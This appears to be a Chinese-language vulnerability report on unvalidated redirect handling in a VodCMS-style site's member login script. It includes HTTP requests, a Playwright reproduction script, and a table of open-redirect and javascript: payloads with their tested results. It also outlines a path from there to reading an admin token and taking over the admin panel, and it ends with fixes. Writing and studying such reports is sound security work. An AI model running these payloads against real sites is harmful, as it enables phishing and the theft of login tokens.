# VodCMS 会员登录 redirect 参数无协议/同源校验

同一处 sink（`/js/member-auth.js`）有两种可利用面，实测均已成立：

- **A. javascript: 同源执行**（DOM output encoding 缺失）——登录成功后脚本在目标源执行。
- **B. 任意外域开放重定向**（open redirect）——登录成功后浏览器真实离开目标站点。

## 前置条件
- 目标为 VodCMS 系影视站，会员登录页 `/user/login?redirect=...`，前端脚本 `/js/member-auth.js`，后端 `POST /api/v1/member/login`。
- 站点开放会员注册（自建一个账号即可，本例 id=13）。
- 受害者（或管理员）必须在**带 payload 的登录页**上真实提交一次登录；单纯打开页面不会触发。
- A 面额外要求页面无 `script-src` CSP（本例无 CSP）；B 面不受 CSP 影响。

## 根因（sink）
```js
// /js/member-auth.js 约 155-156 行
const params = new URLSearchParams(location.search);
location.href = params.get('redirect') || '/user/center';
```
没有 `new URL(location.origin)` 同源校验、没有 `startsWith('/')` 站内路径校验、没有 http/https 协议白名单；赋值发生在登录成功之后。

## 复现步骤

### 1) 确认参数被接受 + 定位脚本
```http
GET /user/login?redirect=https%3A%2F%2Fexample.org%2Fx HTTP/1.1
Host: <TARGET>
```
期望 200，页面含 `id="member-login-form"` 与 `<script src="/js/member-auth.js?v=...">`。再取 JS 确认 sink：
```http
GET /js/member-auth.js HTTP/1.1
Host: <TARGET>
```
期望看到 `location.href = params.get('redirect') || '/user/center';` 且附近无白名单判断。

### 2) 准备一个会员账号并确认登录接口
```http
POST /api/v1/member/login HTTP/1.1
Host: <TARGET>
Content-Type: application/json

{"username":"<自建用户名>","password":"<自建口令>"}
```
期望 200 `{"code":0,"msg":"success","data":{"member":{"id":13,...},"token":"<JWT>"}}`。

### 3) 真实浏览器触发（Playwright）
```python
from urllib.parse import quote
from playwright.sync_api import sync_playwright

BASE = "http://<TARGET>"
payload = "https://example.org/x"          # B 面；A 面换成 javascript:...
url = f"{BASE}/user/login?redirect=" + quote(payload, safe='')

with sync_playwright() as p:
    b = p.chromium.launch(args=["--no-proxy-server"])
    pg = b.new_page()
    pg.goto(url)
    pg.fill("input[name=username]", "<自建用户名>")
    pg.fill("input[name=password]", "<自建口令>")
    pg.click("button[type=submit]")
    pg.wait_for_timeout(3000)
    print("FINAL_URL:", pg.url)
    print("TITLE:", pg.title())
    print("BODY:", pg.inner_text("body")[:300])
    b.close()
```

### 4) payload 清单

| 目的 | payload（原串，URL 编码后放参数） | 实测结果 |
|---|---|---|
| B：绝对外域 | `https://example.org/x` | final_url = `https://example.org/x`，title `Example Domain` |
| B：协议相对 | `//example.org` | final_url = `https://example.org/` |
| B：反斜杠变形 | `/\example.org` | final_url = `https://example.org/`（浏览器把 `\` 归一化为 `//`） |
| B：省略斜杠 | `https:example.org` | final_url = `https://example.org/` |
| B：正控（站内） | `/user/center` | 停留 `<TARGET>/user/center`，title `会员中心 - 映界影视` |
| A：证明同源执行 | `javascript:'ORIGIN='+location.origin+'|DOMAIN='+document.domain` | URL 仍停留登录页，正文出现 `ORIGIN=<目标源>|DOMAIN=<目标域>` |
| A：列出同源 localStorage 键名 | `javascript:'KEYS='+Object.keys(localStorage).join(',')` | 正文 `KEYS=vodcms_member_token,vodcms_member_profile`（仅键名） |
| A：最小化验证（不离站） | `javascript:document.title='MKR<随机>'` | 标题被改写，未离站 |

## 判据
**B（开放重定向）成立**：登录提交后 `page.url` 的 origin 不等于目标 origin，且 `page.title()`/页面内容属于攻击者站点；四种写法中至少绝对 URL 与协议相对同时成立即可定论。必须带一条正控（`redirect=/user/center` 停留在站内），以排除「站点本来就跳固定外域」。
**A（同源执行）成立**：`page.url` 仍停在 `/user/login?redirect=...`（没有离站），且正文出现 payload 计算结果、`document.domain` 等于目标域。
证伪条件：任一 payload 最终仍停留在目标同源路径 → 对应面不成立。

## 影响与升级路径
- B 面：登录页是天然可信入口，`redirect=` 可把用户（含管理员）在完成登录后被送到仿冒站，构成钓鱼/品牌滥用与凭据二次收割入口。可配合 A 面或直接投递。
- A 面：任意登录用户可被诱导在目标源执行 JS：读同源 localStorage、改写页面、发起同源 API。
- 会员面 `/user/` 与后台 `/admin/` **同源**，后台超管 JWT 也存在 localStorage（键名 `vodcms_admin_token`）；若能让管理员在带 payload 的登录页登录，存在读令牌→后台接管的组合升级空间（本条仅验证键名可见，未读取 token 值）。
- 修复时两处需同改，否则过滤掉 `javascript:` 仍会留下 B 面。

## 失败 / 假阴性常见原因
1. 已登录会话访问 `/user/login` 直接跳走，不进表单 → 用登出态或全新浏览器上下文。
2. 无头浏览器只在地址栏输 payload、未真实提交表单 → `location.href` 赋值不触发。
3. payload 未 URL 编码（`:`、`'`、`+`、`|`、`/` 会截断参数）→ `quote(payload, safe='')`。
4. 用 curl/跟随重定向判断 → 服务端 302 与前端 JS 跳转是两回事，必须真实浏览器看 `page.url`。
5. 站点有 CSP `script-src` → A 面被拦，但 B 面仍成立，别据此判整条不成立。
6. 登录接口要图形验证码/短信 → 走真实浏览器表单流程，别硬打 API。
7. 只测 `//example.org` 被拦就收手 → 再试 `https://`、`https:example.org`、`/\example.org` 等变形。

## 修复建议
- redirect 只允许**站内相对路径**：必须 `startsWith('/')` 且不以 `//` 或 `/\` 开头；拒绝 `javascript:`、`data:`、`vbscript:` 与任何绝对 URL；
- 更稳妥：服务端签发一次性跳转票据映射到固定路由，前端不做任意 URL 赋值；
- 后台超管 token 改 HttpOnly Cookie，避免同源任意 JS 可读。